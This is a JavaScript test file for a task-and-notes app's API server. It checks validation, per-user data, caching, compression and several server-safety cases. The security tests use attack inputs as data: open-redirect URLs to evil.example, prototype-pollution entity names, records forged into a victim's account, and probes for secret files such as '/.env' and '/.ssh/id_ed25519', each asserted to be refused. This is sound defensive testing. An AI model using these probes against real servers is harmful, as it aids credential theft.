    const tag = (await invoke("/api/apps/test-app/entities/SavedTag", { method: "POST", headers, body: { name: "Run a marathon" } })).body;
    expect(tag.expedition_json).toBe("");
    expect(JSON.parse((await put(tag.id, { expedition_json: JSON.stringify(expedition) })).body.expedition_json)).toEqual(expedition);

    for (const [value, message] of [
      ["{not json", "expedition_json isn't an expedition."],
      [JSON.stringify({ ...expedition, by: "someday" }), "expedition_json has a summit day that isn't a date."],
      [JSON.stringify({ ...expedition, flag: "<b>" }), 'expedition_json has an unknown setting "flag".'],
    ]) {
      const refused = await put(tag.id, { expedition_json: value });
      expect(refused.statusCode).toBe(400);
      expect(refused.body.message).toBe(message);
    }
    // Renamed, it is the same expedition; given up, an ordinary tag.
    expect(JSON.parse((await put(tag.id, { name: "Run it" })).body.expedition_json)).toEqual(expedition);
    expect((await put(tag.id, { expedition_json: "" })).body.expedition_json).toBe("");
  });
});

describe("a note's schedule", () => {
  it("round-trips, and a broken one is refused rather than stored", async () => {
    const token = await login("schedule@example.com");
    const headers = { Authorization: `Bearer ${token}`, "Content-Type": "application/json" };
    const created = await invoke("/api/apps/test-app/entities/Note", { method: "POST", headers, body: { title: "Saturday" } });
    expect(created.body.schedule_json).toBe("");

    const schedule = changeEnd(newSchedule(), 7, 450).schedule;
    const saved = await invoke(`/api/apps/test-app/entities/Note/${created.body.id}`, {
      method: "PUT",
      headers,
      body: { schedule_json: JSON.stringify(schedule) },
    });
    expect(saved.statusCode).toBe(200);
    expect(JSON.parse(saved.body.schedule_json)).toEqual(schedule);

    const overlapping = { ...schedule, slots: schedule.slots.map((slot, i) => (i === 3 ? { ...slot, start: slot.start - 5 } : slot)) };
    for (const [body, message] of [
      [{ schedule_json: JSON.stringify(overlapping) }, "schedule_json has slots that overlap or leave gaps."],
      [{ schedule_json: "{not json" }, "schedule_json isn't a schedule."],
      [{ schedule_json: JSON.stringify({ ...schedule, gap: -5 }) }, "schedule_json has a gap that isn't 0–240 minutes."],
    ]) {
      const refused = await invoke(`/api/apps/test-app/entities/Note/${created.body.id}`, { method: "PUT", headers, body });
      expect(refused.statusCode).toBe(400);
      expect(refused.body.message).toBe(message);
    }
    const stored = await invoke(`/api/apps/test-app/entities/Note/${created.body.id}`, { headers });
    expect(JSON.parse(stored.body.schedule_json)).toEqual(schedule);

    // Recently deleted keeps it too.
    const trashed = await invoke("/api/apps/test-app/entities/DeletedNote", {
      method: "POST",
      headers,
      body: { note_id: created.body.id, title: "Saturday", schedule_json: JSON.stringify(schedule) },
    });
    expect(trashed.statusCode).toBe(201);
    expect(JSON.parse(trashed.body.schedule_json)).toEqual(schedule);
  });
});

describe("pinned schedule settings", () => {
  it("are kept per person, only what makes sense, and exported", async () => {
    const token = await login("pins@example.com");
    const headers = { Authorization: `Bearer ${token}`, "Content-Type": "application/json" };
    const none = await invoke("/api/apps/test-app/schedule-defaults", { headers });
    expect(none.body).toEqual({ defaults: {}, similar_tasks: "ask" });

    const saved = await invoke("/api/apps/test-app/schedule-defaults", {
      method: "PUT",
      headers,
      body: { defaults: { dayStart: 420, gap: 5, cascade: "sideways", slot: 3, now: false, html: "<b>" } },
    });
    expect(saved.statusCode).toBe(200);
    expect(saved.body).toEqual({ defaults: { dayStart: 420, gap: 5, now: false }, similar_tasks: "ask" });

    // What to do with a slot like a task already on the day: changed on its
    // own, without touching the pins; anything unknown is "ask".
    const merge = await invoke("/api/apps/test-app/schedule-defaults", { method: "PUT", headers, body: { similar_tasks: "merge" } });
    expect(merge.body).toEqual({ defaults: { dayStart: 420, gap: 5, now: false }, similar_tasks: "merge" });
    const junk = await invoke("/api/apps/test-app/schedule-defaults", { method: "PUT", headers, body: { similar_tasks: "explode" } });
    expect(junk.body.similar_tasks).toBe("ask");
    expect((await invoke("/api/apps/test-app/schedule-defaults", { headers })).body.defaults).toEqual({ dayStart: 420, gap: 5, now: false });

    // Someone else's are their own.
    const other = await login("pins-other@example.com");
    expect((await invoke("/api/apps/test-app/schedule-defaults", { headers: { Authorization: `Bearer ${other}` } })).body.defaults).toEqual({});
    // Signed out: no.
    expect((await invoke("/api/apps/test-app/schedule-defaults", {})).statusCode).toBe(401);

    const zip = await invokeRaw("/api/apps/test-app/export", { headers: { Authorization: `Bearer ${token}` } });
    const files = readZip(zip.body);
    const data = JSON.parse(files.get([...files.keys()].find((n) => n.endsWith("/data.json"))).toString("utf8"));
    expect(data.schedule_defaults).toEqual({ dayStart: 420, gap: 5, now: false });
  });
});

describe("how the mountain is arranged", () => {
  it("is kept per person, cleaned, forgotten on request, and exported", async () => {
    const token = await login("mountain@example.com");
    const headers = { Authorization: `Bearer ${token}`, "Content-Type": "application/json" };
    const at = "/api/apps/test-app/world-layout";
    expect((await invoke(at, { headers })).body).toEqual({ layout: null });
    const saved = await invoke(at, {
      method: "PUT",
      headers,
      body: { layout: { tags: ["work", "work", "", 4, "x".repeat(400), "home"], spots: { notes: [60.123, -20], "tag:work": [1, 2, 3], home: ["1", 2], far: [9000, 0] }, more: true } },
    });
    expect(saved.statusCode).toBe(200);
    const kept = { tags: ["work", "home"], spots: { notes: [60.1, -20] } };
    expect(saved.body).toEqual({ layout: kept });
    expect((await invoke(at, { headers })).body).toEqual({ layout: kept });

    const other = await login("mountain-other@example.com");
    expect((await invoke(at, { headers: { Authorization: `Bearer ${other}` } })).body.layout).toBeNull();
    expect((await invoke(at, {})).statusCode).toBe(401);

    const zip = await invokeRaw("/api/apps/test-app/export", { headers: { Authorization: `Bearer ${token}` } });
    const files = readZip(zip.body);
    const data = JSON.parse(files.get([...files.keys()].find((n) => n.endsWith("/data.json"))).toString("utf8"));
    expect(data.world_layout).toEqual(kept);

    // No tags on it at all is a choice, not "never arranged".
    expect((await invoke(at, { method: "PUT", headers, body: { layout: { tags: [], spots: {} } } })).body).toEqual({ layout: { tags: [], spots: {} } });
    expect((await invoke(at, { method: "PUT", headers, body: { layout: null } })).body).toEqual({ layout: null });
    expect((await invoke("/api/apps/test-app/home-layout", { headers })).body).toEqual({ layout: null });
  });
});

describe("the Home page's layout", () => {
  it("is kept per person, cleaned, forgotten on request, and exported", async () => {
    const token = await login("home@example.com");
    const headers = { Authorization: `Bearer ${token}`, "Content-Type": "application/json" };
    // Never arranged: null, so the app shows its own starting layout.
    expect((await invoke("/api/apps/test-app/home-layout", { headers })).body).toEqual({ layout: null });

    const saved = await invoke("/api/apps/test-app/home-layout", {
      method: "PUT",
      headers,
      body: {
        layout: [
          { id: "today", size: "half", options: { rows: 5, tag: "work", shown: true, html: { a: 1 }, "bad name": 1, long: "x".repeat(81), nan: Number.NaN } },
          { id: "tags", size: "enormous", options: "lots" },
          { id: "today", size: "full" },
          { id: "<script>", size: "half" },
          "week",
          { id: "week", size: "full", html: "<b>" },
        ],
      },
    });
    expect(saved.statusCode).toBe(200);
    // A block's own settings survive only as small plain values.
    const kept = [
      { id: "today", size: "half", options: { rows: 5, tag: "work", shown: true } },
      { id: "tags", size: "third" },
      { id: "week", size: "full" },
    ];
    expect(saved.body).toEqual({ layout: kept });
    expect((await invoke("/api/apps/test-app/home-layout", { headers })).body).toEqual({ layout: kept });

    // Someone else's is their own; signed out gets nothing.
    const other = await login("home-other@example.com");
    expect((await invoke("/api/apps/test-app/home-layout", { headers: { Authorization: `Bearer ${other}` } })).body.layout).toBeNull();
    expect((await invoke("/api/apps/test-app/home-layout", {})).statusCode).toBe(401);

    const zip = await invokeRaw("/api/apps/test-app/export", { headers: { Authorization: `Bearer ${token}` } });
    const files = readZip(zip.body);
    const data = JSON.parse(files.get([...files.keys()].find((n) => n.endsWith("/data.json"))).toString("utf8"));
    expect(data.home_layout).toEqual(kept);

    // Every block removed is a layout too, not "never arranged".
    expect((await invoke("/api/apps/test-app/home-layout", { method: "PUT", headers, body: { layout: [] } })).body).toEqual({ layout: [] });
    // Reset: forget it.
    expect((await invoke("/api/apps/test-app/home-layout", { method: "PUT", headers, body: { layout: null } })).body).toEqual({ layout: null });
    // The other settings on the row were left alone throughout.
    expect((await invoke("/api/apps/test-app/schedule-defaults", { headers })).body).toEqual({ defaults: {}, similar_tasks: "ask" });
  });
});

describe("registry entities: DeletedNote", () => {
  it("supports CRUD, defaults expiry from retention, and purges expired records lazily", async () => {
    const token = await login("isaac@example.com");
    const auth = { Authorization: `Bearer ${token}` };

    // Create with defaults — deleted_at/expires_at are stamped server-side.
    const created = await invoke("/api/apps/test-app/entities/DeletedNote", {
      method: "POST",
      headers: { ...auth, "Content-Type": "application/json" },
      body: { note_id: "note_x", title: "Trash me", content_text: "body", tags: ["work"], pinned: true },
    });
    expect(created.statusCode).toBe(201);
    expect(created.body.id).toMatch(/^delnote_/);
    expect(created.body.deleted_at).toBeTruthy();
    // retention default is 7 days — expires after deleted_at
    expect(new Date(created.body.expires_at) > new Date(created.body.deleted_at)).toBe(true);
    expect(created.body.tags).toEqual(["work"]);
    expect(created.body.pinned).toBe(true);

    // An already-expired record gets swept on the next list (lazy purge).
    const expired = await invoke("/api/apps/test-app/entities/DeletedNote", {
      method: "POST",
      headers: { ...auth, "Content-Type": "application/json" },
      body: {
        note_id: "note_y",
        title: "Long gone",
        deleted_at: new Date(Date.now() - 10 * 24 * 60 * 60 * 1000).toISOString(),
        expires_at: new Date(Date.now() - 3 * 24 * 60 * 60 * 1000).toISOString(),
      },
    });
    expect(expired.statusCode).toBe(201);

    const listed = await invoke("/api/apps/test-app/entities/DeletedNote", { headers: auth });
    expect(listed.statusCode).toBe(200);
    expect(listed.body.some((r) => r.id === created.body.id)).toBe(true);
    expect(listed.body.some((r) => r.id === expired.body.id)).toBe(false); // purged

    const removed = await invoke(`/api/apps/test-app/entities/DeletedNote/${created.body.id}`, {
      method: "DELETE",
      headers: auth,
    });
    expect(removed.statusCode).toBe(200);
  });
});

describe("server safety", () => {
  const json = (token) => ({ Authorization: `Bearer ${token}`, "Content-Type": "application/json" });

  it("never lets a client create a record inside someone else's account", async () => {
    const victim = await login("victim@example.com");
    const attacker = await login("attacker@example.com");

    const planted = await invoke("/api/apps/test-app/entities/Task", {
      method: "POST",
      headers: json(attacker),
      body: {
        title: "Planted",
        due_date: "2026-09-25",
        // Naming the victim used to be enough to land in their account.
        created_by: "victim@example.com",
        created_by_id: "anything",
      },
    });
    expect(planted.statusCode).toBe(201);
    expect(planted.body.created_by).toBe("attacker@example.com");

    const victimTasks = await invoke("/api/apps/test-app/entities/Task", { headers: json(victim) });
    expect(victimTasks.body.some((t) => t.title === "Planted")).toBe(false);
  });

  it("404s entity names that only exist on Object.prototype", async () => {
    const token = await login("proto@example.com");
    for (const name of ["constructor", "toString", "__proto__", "hasOwnProperty"]) {
      const result = await invoke(`/api/apps/test-app/entities/${name}`, { headers: json(token) });
      expect(result.statusCode).toBe(404);
      expect(result.body.code).toBe("unknown_entity");
    }
  });

  it("rejects wrong shapes with a 400 instead of a driver error", async () => {
    const token = await login("shapes@example.com");
    const post = (body) =>
      invoke("/api/apps/test-app/entities/Task", { method: "POST", headers: json(token), body });

    expect((await post({ title: "ok", description: { nested: true } })).statusCode).toBe(400);
    expect((await post({ title: "ok", tags: { not: "a list" } })).statusCode).toBe(400);
    expect((await post({ title: "ok", tags: [{ tag: 1 }] })).statusCode).toBe(400);
    expect((await post(["an", "array"])).statusCode).toBe(400);
  });

  it("caps field sizes well above anything the app writes", async () => {
    const token = await login("sizes@example.com");
    const post = (body) =>
      invoke("/api/apps/test-app/entities/Task", { method: "POST", headers: json(token), body });

    // A realistic long description — far past the editor's 500 words — is fine.
    const long = await post({ title: "Long", description: "word ".repeat(20_000) });
    expect(long.statusCode).toBe(201);

    const tooLong = await post({ title: "x".repeat(2_001) });
    expect(tooLong.statusCode).toBe(400);
    expect(tooLong.body.code).toBe("field_too_long");

    const tooManyTags = await post({ title: "Tags", tags: Array.from({ length: 101 }, (_, i) => `t${i}`) });
    expect(tooManyTags.statusCode).toBe(400);

    // Updates are held to the same rules.
    const update = await invoke(`/api/apps/test-app/entities/Task/${long.body.id}`, {
      method: "PUT",
      headers: json(token),
      body: { title: "y".repeat(5_000) },
    });
    expect(update.statusCode).toBe(400);
  });

  it("refuses oversized bodies — including on login, before anyone is signed in", async () => {
    const hugeLogin = await invoke("/api/apps/test-app/auth/login", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: { email: "a@example.com", password: "p".repeat(100 * 1024) },
    });
    expect(hugeLogin.statusCode).toBe(413);
    expect(hugeLogin.headers.Connection).toBe("close");

    const token = await login("body@example.com");
    const hugeTask = await invoke("/api/apps/test-app/entities/Task", {
      method: "POST",
      headers: json(token),
      body: { title: "Huge", description_json: "x".repeat(5 * 1024 * 1024) },
    });
    expect(hugeTask.statusCode).toBe(413);
  });

  it("keeps sign-in and sign-out redirects on this app's own origin", async () => {
    const offsite = await invoke(
      `/api/apps/auth/logout?from_url=${encodeURIComponent("https://evil.example/fake-login")}`
    );
    expect(offsite.statusCode).toBe(302);
    expect(offsite.headers.Location).toBe("http://127.0.0.1:4173/login");

    const onsite = await invoke(`/api/apps/auth/logout?from_url=${encodeURIComponent("/login?bye=1")}`);
    expect(onsite.headers.Location).toBe("http://127.0.0.1:4173/login?bye=1");

    // Google isn't configured here, so sign-in bounces to /login carrying
    // only a same-origin path — never the off-site address.
    const signIn = await invoke(
      `/api/apps/auth/login?app_id=test-app&from_url=${encodeURIComponent("https://evil.example/")}`
    );
    expect(signIn.statusCode).toBe(302);
    expect(String(signIn.headers.Location).startsWith("http://127.0.0.1:4173/login")).toBe(true);
    expect(signIn.headers.Location).not.toContain("evil.example");
  });
});

describe("CORS", () => {
  it("allows credentialed calls from the app's own origin only", async () => {
    const own = await invoke("/api/health", { headers: { Origin: "http://127.0.0.1:4173" } });
    expect(own.headers["Access-Control-Allow-Origin"]).toBe("http://127.0.0.1:4173");
    expect(own.headers["Access-Control-Allow-Credentials"]).toBe("true");

    // Any other site used to be echoed straight back with credentials allowed.
    const other = await invoke("/api/health", { headers: { Origin: "https://evil.example" } });
    expect(other.headers["Access-Control-Allow-Origin"]).toBeUndefined();
    expect(other.headers["Access-Control-Allow-Credentials"]).toBeUndefined();
    expect(other.headers.Vary).toBe("Origin, Accept-Encoding");
  });
});

describe("answers that haven't changed, and smaller ones", () => {
  const TASKS = "/api/apps/test-app/entities/Task?sort=-created_date&limit=5000";
  const json = (token) => ({ Authorization: `Bearer ${token}`, "Content-Type": "application/json" });
  const addTask = async (token, title) => {
    const made = await invoke("/api/apps/test-app/entities/Task", {
      method: "POST",
      headers: json(token),
      body: { title, due_date: "2026-11-10", description: "x".repeat(300) },
    });
    expect(made.statusCode).toBe(201);
    return made.body;
  };
  /** The list as a browser asks for it: able to read gzip. */
  const listZipped = async (token, extra = {}) => {
    const result = await invokeRaw(TASKS, { headers: { ...json(token), "Accept-Encoding": "gzip, deflate, br", ...extra } });
    const zipped = result.headers["Content-Encoding"] === "gzip";
    const text = (zipped ? gunzipSync(result.body) : result.body).toString("utf8");
    return { ...result, zipped, tasks: text ? JSON.parse(text) : null };
  };

  it("sends a long list compressed to a browser that can read it, and plain to one that can't", async () => {
    const token = await login("zip@example.com");
    for (const title of ["One", "Two", "Three", "Four", "Five"]) await addTask(token, title);

    const plain = await invoke(TASKS, { headers: json(token) });
    expect(plain.headers["Content-Encoding"]).toBeUndefined();
    expect(plain.body.map((t) => t.title).sort()).toEqual(["Five", "Four", "One", "Three", "Two"]);

    const zipped = await listZipped(token);
    expect(zipped.zipped).toBe(true);
    expect(zipped.headers["Content-Length"]).toBe(zipped.body.length);
    expect(zipped.body.length).toBeLessThan(JSON.stringify(plain.body).length / 2);
    expect(zipped.tasks).toEqual(plain.body);
    // Asked again, the kept copy is the same list — compressed or not.
    expect((await listZipped(token)).tasks).toEqual(plain.body);
    expect((await invoke(TASKS, { headers: json(token) })).body).toEqual(plain.body);

    // "gzip;q=0" is a browser saying it can't.
    const refused = await invokeRaw(TASKS, { headers: { ...json(token), "Accept-Encoding": "gzip;q=0, identity" } });
    expect(refused.headers["Content-Encoding"]).toBeUndefined();
    expect(JSON.parse(refused.body.toString("utf8"))).toEqual(plain.body);

    // A short answer isn't worth compressing.
    const short = await invokeRaw("/api/health", { headers: { "Accept-Encoding": "gzip" } });
    expect(short.headers["Content-Encoding"]).toBeUndefined();
  });

  it("answers \"nothing has changed\" without sending the list again, until something does", async () => {
    const token = await login("etag@example.com");
    const first = await addTask(token, "First");

    const full = await listZipped(token);
    const etag = String(full.headers.ETag);
    expect(etag).toMatch(/^W\/"[\w-]+"$/);
    expect(full.headers["Cache-Control"]).toBe("no-store");

    const same = await listZipped(token, { "If-None-Match": etag });
    expect(same.statusCode).toBe(304);
    expect(same.body.length).toBe(0);
    expect(same.headers.ETag).toBe(etag);
    // The same answer whether or not it would have been compressed.
    expect((await invokeRaw(TASKS, { headers: { ...json(token), "If-None-Match": etag } })).statusCode).toBe(304);

    // A change through the app: the whole list comes back, with the change.
    await invoke(`/api/apps/test-app/entities/Task/${first.id}`, { method: "PUT", headers: json(token), body: { title: "First, renamed" } });
    const changed = await listZipped(token, { "If-None-Match": etag });
    expect(changed.statusCode).toBe(200);
    expect(changed.tasks.map((t) => t.title)).toEqual(["First, renamed"]);
    expect(changed.headers.ETag).not.toBe(etag);

    // A change made behind the routes' back — a calendar sync, a restore —
    // is a change all the same.
    db.prepare("UPDATE tasks SET title = ? WHERE id = ?").run("Renamed by a sync", first.id);
    const synced = await listZipped(token, { "If-None-Match": String(changed.headers.ETag) });
    expect(synced.statusCode).toBe(200);
    expect(synced.tasks.map((t) => t.title)).toEqual(["Renamed by a sync"]);

    // So is one made by another program with the database open.
    const elsewhere = new DatabaseSync(config.dbFile);
    elsewhere.prepare("UPDATE tasks SET title = ? WHERE id = ?").run("Renamed from outside", first.id);
    elsewhere.close();
    const outside = await listZipped(token, { "If-None-Match": String(synced.headers.ETag) });
    expect(outside.statusCode).toBe(200);
    expect(outside.tasks.map((t) => t.title)).toEqual(["Renamed from outside"]);

    // A different question is a different answer.
    const done = await invoke("/api/apps/test-app/entities/Task?sort=-created_date&limit=5000&q=%7B%22status%22%3A%22done%22%7D", { headers: json(token) });
    expect(done.body).toEqual([]);

    // Only a GET can be "unchanged": saving twice saves twice.
    const again = await invoke(`/api/apps/test-app/entities/Task/${first.id}`, {
      method: "PUT",
      headers: { ...json(token), "If-None-Match": "*" },
      body: { title: "Renamed from outside" },
    });
    expect(again.statusCode).toBe(200);
    expect(again.headers.ETag).toBeUndefined();
  });

  it("never hands one person the list kept for another", async () => {
    const mine = await login("kept-mine@example.com");
    const theirs = await login("kept-theirs@example.com");
    await addTask(mine, "Mine alone");

    const myList = await listZipped(mine);
    expect(myList.tasks.map((t) => t.title)).toEqual(["Mine alone"]);
    // The same address, the same question, another person.
    const theirList = await listZipped(theirs, { "If-None-Match": String(myList.headers.ETag) });
    expect(theirList.statusCode).toBe(200);
    expect(theirList.tasks).toEqual([]);
    expect((await listZipped(mine)).tasks.map((t) => t.title)).toEqual(["Mine alone"]);
    // And no list at all without signing in.
    expect((await invokeRaw(TASKS, { headers: { "If-None-Match": String(myList.headers.ETag) } })).statusCode).toBe(401);
  });

  it("sends the app's own files compressed, and leaves pictures and small files as they are", async () => {
    const script = `// the app\n${'console.log("a line of the app");\n'.repeat(200)}`;
    const picture = randomBytes(4096);
    mkdirSync(join(config.distRoot, "assets"), { recursive: true });
    writeFileSync(join(config.distRoot, "assets", "big-91ab3c.js"), script);
    writeFileSync(join(config.distRoot, "assets", "tiny-000001.js"), "1;\n");
    writeFileSync(join(config.distRoot, "assets", "photo-77aa10.png"), picture);
    const gzip = { "Accept-Encoding": "gzip, br" };

    const zipped = await invokeRaw("/assets/big-91ab3c.js", { headers: gzip });
    expect(zipped.statusCode).toBe(200);
    expect(zipped.headers["Content-Encoding"]).toBe("gzip");
    expect(zipped.headers["Content-Type"]).toBe("application/javascript; charset=utf-8");
    expect(zipped.headers["Cache-Control"]).toBe("public, max-age=31536000, immutable");
    expect(zipped.headers.Vary).toBe("Origin, Accept-Encoding");
    expect(zipped.body.length).toBeLessThan(script.length / 10);
    expect(gunzipSync(zipped.body).toString("utf8")).toBe(script);
    // The second time it comes from the copy already made.
    expect(gunzipSync((await invokeRaw("/assets/big-91ab3c.js", { headers: gzip })).body).toString("utf8")).toBe(script);

    const plain = await invokeRaw("/assets/big-91ab3c.js");
    expect(plain.headers["Content-Encoding"]).toBeUndefined();
    expect(plain.body.toString("utf8")).toBe(script);

    const tiny = await invokeRaw("/assets/tiny-000001.js", { headers: gzip });
    expect(tiny.headers["Content-Encoding"]).toBeUndefined();
    expect(tiny.body.toString("utf8")).toBe("1;\n");

    const photo = await invokeRaw("/assets/photo-77aa10.png", { headers: gzip });
    expect(photo.headers["Content-Encoding"]).toBeUndefined();
    expect(photo.body.equals(picture)).toBe(true);

    // The list of the build's files is how a new build is noticed, so it
    // is never kept by a browser.
    writeFileSync(join(config.distRoot, "asset-list.json"), JSON.stringify(["/assets/big-91ab3c.js"]));
    const list = await invokeRaw("/asset-list.json");
    expect(list.headers["Cache-Control"]).toBe("no-store");
    expect(JSON.parse(list.body.toString("utf8"))).toEqual(["/assets/big-91ab3c.js"]);

    // A new build under the same name is never answered with the old copy.
    const rebuilt = script.replace("// the app", "// the app, rebuilt");
    writeFileSync(join(config.distRoot, "assets", "big-91ab3c.js"), rebuilt);
    expect(gunzipSync((await invokeRaw("/assets/big-91ab3c.js", { headers: gzip })).body).toString("utf8")).toBe(rebuilt);
  });
});

describe("a create asked for twice", () => {
  const json = (token, key) => ({
    Authorization: `Bearer ${token}`,
    "Content-Type": "application/json",
    ...(key ? { "Idempotency-Key": key } : {}),
  });
  const TASKS = "/api/apps/test-app/entities/Task";
  const titles = async (token) => (await invoke(TASKS, { headers: json(token) })).body.map((t) => t.title).sort();

  it("makes one record when the app repeats a create under the same name", async () => {
    const token = await login("once@example.com");
    const key = "offline_1731200000000_ab12cd";

    const first = await invoke(TASKS, { method: "POST", headers: json(token, key), body: { title: "Sent twice", due_date: "2026-11-10" } });
    expect(first.statusCode).toBe(201);
    // The answer never arrived; the app sends it again.
    const second = await invoke(TASKS, { method: "POST", headers: json(token, key), body: { title: "Sent twice", due_date: "2026-11-10" } });
    expect(second.statusCode).toBe(200);
    expect(second.headers["Idempotent-Replayed"]).toBe("true");
    expect(second.body.id).toBe(first.body.id);
    expect(second.body.title).toBe("Sent twice");
    expect(await titles(token)).toEqual(["Sent twice"]);

    // Another name, or none, is another task.
    await invoke(TASKS, { method: "POST", headers: json(token, "offline_1731200000001_zz99zz"), body: { title: "A different one" } });
    await invoke(TASKS, { method: "POST", headers: json(token), body: { title: "Sent twice" } });
    expect(await titles(token)).toEqual(["A different one", "Sent twice", "Sent twice"]);

    // A name that isn't a plain short one is ignored, not trusted.
    for (const bad of ["x", "has spaces in it", "a".repeat(200)]) {
      const made = await invoke(TASKS, { method: "POST", headers: json(token, bad), body: { title: "Odd name" } });
      expect(made.statusCode).toBe(201);
    }
    expect((await titles(token)).filter((t) => t === "Odd name")).toHaveLength(3);
  });

  it("keeps names apart by person and by kind of record", async () => {
    const mine = await login("once-mine@example.com");
    const theirs = await login("once-theirs@example.com");
    const key = "offline_1731200000002_shared";

    const myTask = await invoke(TASKS, { method: "POST", headers: json(mine, key), body: { title: "Mine" } });
    const theirTask = await invoke(TASKS, { method: "POST", headers: json(theirs, key), body: { title: "Theirs" } });
    expect(theirTask.statusCode).toBe(201);
    expect(theirTask.body.id).not.toBe(myTask.body.id);
    expect(await titles(theirs)).toEqual(["Theirs"]);

    const myNote = await invoke("/api/apps/test-app/entities/Note", { method: "POST", headers: json(mine, key), body: { title: "A note under the same name" } });
    expect(myNote.statusCode).toBe(201);
    expect(myNote.body.id).not.toBe(myTask.body.id);
  });

  it("leaves a record deleted since deleted, and says which it was", async () => {
    const token = await login("once-gone@example.com");
    const key = "offline_1731200000003_gone01";
    const made = await invoke(TASKS, { method: "POST", headers: json(token, key), body: { title: "Made, then deleted" } });
    await invoke(`${TASKS}/${made.body.id}`, { method: "DELETE", headers: json(token) });

    const again = await invoke(TASKS, { method: "POST", headers: json(token, key), body: { title: "Made, then deleted" } });
    expect(again.statusCode).toBe(200);
    expect(again.body).toEqual({ id: made.body.id, gone: true });
    expect(await titles(token)).toEqual([]);
  });

  it("forgets names after a month", async () => {
    const token = await login("once-old@example.com");
    const key = "offline_1731200000004_old001";
    await invoke(TASKS, { method: "POST", headers: json(token, key), body: { title: "Long ago" } });
    db.prepare("UPDATE created_once SET created_date = ? WHERE create_key = ?").run("2026-01-01T00:00:00.000Z", key);
    await invoke("/api/health");
    expect(db.prepare("SELECT COUNT(*) AS n FROM created_once WHERE create_key = ?").get(key).n).toBe(0);
  });
});

describe("the built app, and the requests that never get it", () => {
  const PAGE = '<!doctype html><html><head><title>Zephyrly</title></head><body><div id="root"></div></body></html>\n';
  const SCRIPT = 'console.log("the app");\n';
  const HTML = "text/html; charset=utf-8";
  const JSON_TYPE = "application/json; charset=utf-8";

  // A stand-in for `npm run build`: the page, one asset, and a dotfile that
  // has no business being there. CI runs these tests before it builds, so the
  // real dist/ can't be counted on.
  beforeAll(() => {
    mkdirSync(join(config.distRoot, "assets"), { recursive: true });
    writeFileSync(join(config.distRoot, "index.html"), PAGE);
    writeFileSync(join(config.distRoot, "assets", "app-4f3a9c.js"), SCRIPT);
    writeFileSync(join(config.distRoot, ".DS_Store"), "left behind by Finder");
    mkdirSync(join(config.distRoot, "fonts"), { recursive: true });
    writeFileSync(join(config.distRoot, "fonts", "jost-latin.woff2"), "font");
    writeFileSync(join(config.distRoot, "manifest.json"), '{"name":"Zephyrly"}\n');
    writeFileSync(join(config.distRoot, "icon.svg"), "<svg/>\n");
  });

  const get = async (path) => {
    const { statusCode, headers, body } = await invokeRaw(path);
    return { status: statusCode, type: headers["Content-Type"], cache: headers["Cache-Control"], text: body.toString("utf8") };
  };
  const expectThePage = async (path) => {
    expect(await get(path), path).toEqual({ status: 200, type: HTML, cache: "no-store", text: PAGE });
  };
  /** The server's ordinary JSON 404, and none of the page. */
  const expectNotFound = async (path) => {
    const result = await get(path);
    expect({ status: result.status, type: result.type }, path).toEqual({ status: 404, type: JSON_TYPE });
    expect(JSON.parse(result.text), path).toEqual({ message: "Route not found.", code: "not_found" });
    expect(result.text, path).not.toContain('<div id="root">');
  };

  it("serves the page for the app's own routes, and files that exist", async () => {
    for (const path of ["/", "/Today", "/Settings", "/Notes", "/RecentlyDeleted", "/login", "/auth/callback", "/Calendar?task=abc"]) {
      await expectThePage(path);
    }
    // The one route with a made-up part: the id is base64url, which can start
    // with "-" or "_" but never with a dot.
    await expectThePage("/connect/-_Zk3vQ9x0aB7cD1eF2gH3iJ4kL5mN6o");

    expect(await get("/assets/app-4f3a9c.js")).toEqual({
      status: 200,
      type: "application/javascript; charset=utf-8",
      cache: "public, max-age=31536000, immutable",
      text: SCRIPT,
    });
    // Only a file named after its contents is kept for good. The manifest
    // and the icons keep their names when they change, so they are asked
    // for again within the hour; the typeface within the week.
    expect((await get("/manifest.json")).cache).toBe("public, max-age=3600");
    expect((await get("/icon.svg")).cache).toBe("public, max-age=3600");
    expect((await get("/fonts/jost-latin.woff2")).cache).toBe("public, max-age=604800");
    // A file that isn't there is a 404, as it always was — never the page.
    await expectNotFound("/package.json");
    await expectNotFound("/assets/app-000000.js");
    await expectNotFound("/wp-admin/install.php");
    // With two slashes in front it is the same missing file, not a host called
    // "package.json" and the path "/".
    await expectNotFound("//package.json");
    // And "//" is a path too. Read as a host it was an error, so a 500.
    await expectThePage("//");
    await expectThePage("//[");
  });

  it("sends the page with its script policy, and files and refusals with the basic protections", async () => {
    const policyOf = async (path) => String((await invokeRaw(path)).headers["Content-Security-Policy"]);
    // 16 random bytes, as hex.
    const nonceIn = (policy) => /'nonce-([0-9a-f]{32})'/.exec(policy)?.[1];

    const page = await invokeRaw("/Today");
    const policy = String(page.headers["Content-Security-Policy"]);
    // No inline script in this page, so the only scripts it may run are the
    // site's own files, and one added on the way that carries this response's
    // nonce (Cloudflare's check for bots).
    expect(nonceIn(policy)).toBeTruthy();
    expect(policy).toBe(policyFor(PAGE, nonceIn(policy)));
    expect(policy).toContain(`script-src 'self' 'nonce-${nonceIn(policy)}';`);
    // The nonce is the response's own: the next one gets another.
    expect(nonceIn(await policyOf("/Today"))).not.toBe(nonceIn(policy));
    expect(page.headers["X-Frame-Options"]).toBe("DENY");
    // nosniff is what stops a browser running a file as a script when it isn't one.
    for (const path of ["/Today", "/assets/app-4f3a9c.js", "/.env", "/package.json"]) {
      expect((await invokeRaw(path)).headers["X-Content-Type-Options"], path).toBe("nosniff");
    }

    // A new build whose page has an inline script: the policy is worked out
    // again, and allows that script by its hash.
    const inline = "document.documentElement.classList.add('dark')";
    const pageFile = join(config.distRoot, "index.html");
    writeFileSync(pageFile, PAGE.replace("</head>", `<script>${inline}</script></head>`));
    // Its own modified time, so this doesn't lean on two writes landing in different clock ticks.
    utimesSync(pageFile, new Date(), new Date(Date.now() + 60_000));
    try {
      expect(await policyOf("/Today")).toContain(`script-src 'self' 'sha256-${hashOf("sha256").update(inline).digest("base64")}' 'nonce-`);
    } finally {
      writeFileSync(pageFile, PAGE);
    }
  });

  it("never answers a dotfile or a Vite dev-server path with the page", async () => {
    // What a scanner asked zephyrly.app for on 2026-10-06. None has a file
    // extension, so each used to get the page and a 200.
    for (const path of ["/.env", "/.npmrc", "/.git/config", "/.git/HEAD", "/.ssh/id_ed25519", "/@fs/src/.env", "/@fs/root/.env"]) {
      await expectNotFound(path);
    }
    // The dot can be in any part of the path, and /@ covers all of Vite's.
    for (const path of ["/a/.hidden", "/a/b/.git/config", "/.env/", "/..env", "/.../x", "/@vite/client", "/@id/x", "/@"]) {
